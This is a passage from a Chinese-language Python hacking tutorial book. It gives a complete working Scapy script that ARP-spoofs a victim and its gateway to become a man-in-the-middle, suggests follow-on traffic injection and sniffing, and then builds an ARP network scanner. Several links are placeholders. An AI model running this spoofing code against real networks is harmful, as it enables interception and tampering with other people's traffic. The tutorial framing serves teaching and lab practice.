        print(1, file=f)
```

对于Windows用户，一旦你将`services.py`放在当前目录中，你可以粘贴此函数：

```
def _enable_windows_iproute():
    """
    Enables IP route (IP Forwarding) in Windows
    """
    from services import WService
    # enable Remote Access service
    service = WService("RemoteAccess")
    service.start()
```

以下函数处理在所有平台上启用IP路由：

```
def enable_ip_route(verbose=True):
    """
    Enables IP forwarding
    """
    if verbose:
        print("[!] Enabling IP Routing...")
    _enable_windows_iproute() if "nt" in os.name else _enable_linux_iproute()
    if verbose:
        print("[!] IP Routing enabled.")
```

现在，让我们进入精彩的部分。首先，我们需要一个实用函数，它能让我们获取网络中任何机器的MAC地址：

```python
def get_mac(ip):
    """
    Returns MAC address of any device connected to the network
    If ip is down, returns None instead
    """
    ans, _ = srp(Ether(dst='ff:ff:ff:ff:ff:ff')/ARP(pdst=ip), timeout=3, verbose=0)
    if ans:
        return ans[0][1].src
```

我们使用Scapy的`srp()`函数，它以数据包形式发送请求并持续监听响应；在这个例子中，我们发送ARP请求并监听任何ARP响应。

其次，我们将创建一个函数来完成本教程的核心工作；给定一个**目标IP地址**和一个**主机IP地址**，它会更改**目标IP地址**的ARP缓存，使其认为我们拥有**主机的IP地址**：

```python
def spoof(target_ip, host_ip, verbose=True):
    """
    Spoofs `target_ip` saying that we are `host_ip`.
    it is accomplished by changing the ARP cache of the target (poisoning)
    """
    # get the mac address of the target
    target_mac = get_mac(target_ip)
    # craft the arp 'is-at' operation packet, in other words; an ARP response
    # we don't specify 'hwsrc' (source MAC address)
    # because by default, 'hwsrc' is the real MAC address of the sender (ours)
    arp_response = ARP(pdst=target_ip, hwdst=target_mac, psrc=host_ip, op='is-at')
    # send the packet
    # verbose = 0 means that we send the packet without printing any thing
    send(arp_response, verbose=0)
    if verbose:
        # get the MAC address of the default interface we are using
        self_mac = ARP().hwsrc
        print("[+] Sent to {} : {} is-at {}".format(target_ip, host_ip, self_mac))
```

上述代码获取目标的MAC地址，构造恶意的ARP回复（响应）数据包，然后将其发送出去。

一旦我们想要停止攻击，我们需要将真实的地址重新分配给目标设备（以及网关），如果我们不这样做，受害者将失去互联网连接，并且很明显发生了某些事情，我们不想那样做，我们将连续发送七个合法的ARP回复数据包（一种常见做法）：

```python
def restore(target_ip, host_ip, verbose=True):
    """
    Restores the normal process of a regular network
    This is done by sending the original informations
    (real IP and MAC of `host_ip`) to `target_ip`
    """
    # get the real MAC address of target
    target_mac = get_mac(target_ip)
    # get the real MAC address of spoofed (gateway, i.e router)
    host_mac = get_mac(host_ip)
    # crafting the restoring packet
    arp_response = ARP(pdst=target_ip, hwdst=target_mac, psrc=host_ip,
                       hwsrc=host_mac, op="is-at")
    # sending the restoring packet
    # to restore the network to its normal process
    # we send each reply seven times for a good measure (count=7)
    send(arp_response, verbose=0, count=7)
    if verbose:
        print("[+] Sent to {} : {} is-at {}".format(target_ip, host_ip, host_mac))
```

这与`spoof()`函数类似，唯一的区别是它发送的是几个合法的数据包。换句话说，它发送的是真实信息。

现在我们需要编写主代码，它将无限期地欺骗**目标**和**主机**（网关），直到检测到CTRL+C，然后我们将恢复原始地址：

```python
if __name__ == "__main__":
    # victim ip address
    target = "192.168.1.100"
    # gateway ip address
    host = "192.168.1.1"
    # print progress to the screen
    verbose = True
    # enable ip forwarding
    enable_ip_route()
    try:
        while True:
            # telling the `target` that we are the `host`
            spoof(target, host, verbose)
            # telling the `host` that we are the `target`
            spoof(host, target, verbose)
            # sleep for one second
            time.sleep(1)
    except KeyboardInterrupt:
        print("[!] Detected CTRL+C ! restoring the network, please wait...")
        restore(target, host)
        restore(host, target)
```

我在一台Linux机器上运行了这个脚本。以下是我的结果截图：

![](img/ce56e3401d1cf59e9d69052094d3d98b_236_0.png)

在这个例子中，我使用了我的个人电脑作为受害者。如果你尝试检查你的[ARP缓存](ARP cache)：

![](img/ce56e3401d1cf59e9d69052094d3d98b_236_1.png)

你会看到攻击者的MAC地址（在这种情况下是"192.168.1.105"）与网关的相同。我们完全被愚弄了！

在攻击者的机器上，当你点击CTRL+C关闭程序时，以下是恢复过程的截图：

![](img/ce56e3401d1cf59e9d69052094d3d98b_236_2.png)

回到受害者的机器，你会看到网关的原始MAC地址已恢复：

```
root@rockikz:~# arp
Address              HWtype  HWaddress
_gateway             ether   e8:94:f6:c4:97:3f
192.168.1.105        ether   c8:21:58:df:65:74
```

现在，你可能会说成为中间人有什么好处？嗯，这是一个关键问题。事实上，只要你对Scapy或其他任何中间人工具有丰富的经验，你可以做很多事情；可能性是无穷无尽的。例如，你可以[在HTTP响应中注入javascript代码](https://www.google.com)，[对你的目标进行DNS欺骗](https://www.google.com)，拦截文件并即时修改它们，[网络嗅探](https://www.google.com)和监控，等等。

所以，这是一个ARP欺骗攻击的快速演示，请记住，要合乎道德地使用它！在你自己的私有网络上使用它，不要在你没有授权的网络上使用。

查看这个[教程](https://www.google.com)来检测你网络中的这类攻击！

## 项目28：使用Python中的Scapy制作网络扫描器

使用ARP请求构建一个简单的网络扫描器，并使用Python中的Scapy库监控网络。

网络扫描器对于网络管理员和渗透测试人员来说都是一个重要的元素。它允许用户映射网络，以找到连接到同一网络的设备。

在本教程中，你将学习如何使用Python中的Scapy库构建一个简单的网络扫描器。

我假设你已经安装了它，如果没有，请随时查看这些教程：

- [如何在Windows上安装Scapy](https://www.google.com/search?q=How+to+Install+Scapy+on+Windows)
- [如何在Ubuntu上安装Scapy](https://www.google.com/search?q=How+to+Install+Scapy+on+Ubuntu)

你也可以参考[Scapy的官方文档](https://scapy.readthedocs.io/en/latest/)。

回到正题，有很多方法可以扫描单个网络中的计算机，但我们将使用一种流行的方法，即使用**ARP**请求。

首先，我们需要从scapy导入必要的方法：

```python
from scapy.all import ARP, Ether, srp
```

其次，我们需要制作一个[ARP请求](https://www.google.com/search?q=ARP+request)，如下图所示：

![](img/ce56e3401d1cf59e9d69052094d3d98b_239_0.png)

网络扫描器将发送ARP请求，询问谁拥有某个特定的IP地址，假设是"192.168.1.1"，该IP地址的所有者（目标）将自动响应说他是"192.168.1.1"，在该响应中，MAC地址也将包含在数据包中，这使我们能够在发送[广播数据包](broadcast packet)（向网络中的所有设备发送数据包）时成功检索所有网络用户的IP和MAC地址。

请注意，你可以[更改你机器的MAC地址](change the MAC address)，因此在检索MAC地址时请记住这一点，因为如果你在公共网络中，它们可能会从一次到另一次发生变化。

ARP响应如下图所示：

![](img/ce56e3401d1cf59e9d69052094d3d98b_240_0.png)

那么，让我们来制作这些数据包：

```python
target_ip = "192.168.1.1/24"
# IP Address for the destination
# create ARP packet
arp = ARP(pdst=target_ip)
# create the Ether broadcast packet
# ff:ff:ff:ff:ff:ff MAC address indicates broadcasting
ether = Ether(dst="ff:ff:ff:ff:ff:ff")
# stack them
packet = ether/arp
```

注意：如果你不熟悉IP地址后的"/24"或"/16"表示法，它基本上是一个IP范围，例如，"192.168.1.1/24"是从"192.168.1.0"到"192.168.1.255"的范围，请阅读更多关于[CIDR表示法](https://en.wikipedia.org/wiki/Classless_Inter-Domain_Routing)的内容。

现在我们已经创建了这些数据包，需要使用 `srp()` 函数来发送它们，该函数在第二层发送和接收数据包，我们将超时时间设置为3，这样脚本就不会卡住：

```
result = srp(packet, timeout=3)[0]
```

现在 result 是一个包含 `(sent_packet, received_packet)` 格式配对的列表，让我们遍历它们：

```
# 一个客户端列表，我们将在接下来的循环中填充它
clients = []

for sent, received in result:
    # 对于每个响应，将IP和MAC地址追加到 `clients` 列表
    clients.append({'ip': received.psrc, 'mac': received.hwsrc})
```

现在我们需要做的就是打印这个刚刚填充的列表：

```
# 打印客户端
print("Available devices in the network:")
print("IP" + " "*18+"MAC")
for client in clients:
    print("{:16}    {}".format(client['ip'], client['mac']))
```

完整代码：

```
from scapy.all import ARP, Ether, srp
target_ip = "192.168.1.1/24"
# 目标IP地址
# 创建ARP数据包
arp = ARP(pdst=target_ip)
# 创建Ether广播数据包
# ff:ff:ff:ff:ff:ff MAC地址表示广播
ether = Ether(dst="ff:ff:ff:ff:ff:ff")
# 将它们堆叠
packet = ether/arp

result = srp(packet, timeout=3, verbose=0)[0]

# 一个客户端列表，我们将在接下来的循环中填充它
clients = []

for sent, received in result:
    # 对于每个响应，将IP和MAC地址追加到 `clients` 列表
    clients.append({'ip': received.psrc, 'mac': received.hwsrc})

# 打印客户端
print("Available devices in the network:")
print("IP" + " "*18+"MAC")
for client in clients:
    print("{:16}    {}".format(client['ip'], client['mac']))
```

以下是我个人网络中的结果截图：

![](img/ce56e3401d1cf59e9d69052094d3d98b_242_0.png)

好了，本教程到此结束，看看你如何扩展它，使其更方便地替代其他扫描工具。

如果你想扫描附近的网络，请查看[本教程](this tutorial)。

记住，不要 -paste，自己动手写才能真正理解！

## 总结

本书献给那些每天花时间给我写信的读者。每天早上，我都会收到各种各样的邮件——有些是请求，有些是抱怨，还有极少数只是说声谢谢。所有这些邮件都鼓励并挑战着我作为作者——去更好地完善我的书和我自己。
谢谢！